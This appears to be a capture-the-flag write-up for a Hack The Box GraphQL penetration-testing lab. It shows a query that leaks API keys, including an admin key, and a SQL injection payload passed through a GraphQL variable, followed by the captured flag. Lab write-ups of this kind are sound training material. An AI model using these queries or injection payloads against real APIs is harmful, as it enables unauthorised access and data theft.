---
icon: diagram-project
noIndex: true
---


# Skills assessment

## Skills Assessment

### Scenario

The tech company `Recovera Systems` has commissioned an external penetration test of its backend GraphQL API after taking its public website offline for maintenance in response to a recent security incident. Although the user-facing portion of the platform is temporarily disabled, the underlying GraphQL API remains fully active. The client wants to ensure that no vulnerabilities in its schema design, query handling, or data-exposure logic contributed to the breach or could enable future compromise once the site is restored. Try to apply the techniques learned in this module to identify and assess any vulnerabilities before the company re-enables the website.

<details>

<summary>Exploit the vulnerable GraphQL API to obtain the flag.</summary>

<figure><img src="../../../../../.gitbook/assets/{4BA12FBF-3D84-463F-84AC-8E81E132581A}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```graphql
{
  "query": "{ activeApiKeys { id role key } }"
}
```
{% endcode %}

{% code overflow="wrap" %}
```json
{
  "data": {
    "activeApiKeys": [
      {
        "id": "QXBpS2V5T2JqZWN0OjE=",
        "role": "guest",
        "key": "fbb64ce26fbe8a8d8d6895b8e6ba21a3"
      },
      {
        "id": "QXBpS2V5T2JqZWN0OjI=",
        "role": "guest",
        "key": "9cf8622bbc9fdc78f245663e08e5b4c1"
      },
      {
        "id": "QXBpS2V5T2JqZWN0OjM=",
        "role": "admin",
        "key": "0711a879ed751e63330a78a4b195bbad"
      }
    ]
  }
}
```
{% endcode %}

{% code overflow="wrap" %}
```graphql
{
  "query": "query($apiKey: String!, $lastName: String!) { customerByName(apiKey: $apiKey, lastName: $lastName) { firstName lastName address } }",
  "variables": {
    "apiKey": "0711a879ed751e63330a78a4b195bbad",
    "lastName": "' UNION SELECT 1, 2, 3, flag FROM flag # "
  }
}
```
{% endcode %}

* HTB{f1d663c11e6db634e1c9403d0e8e3a35}

</details>
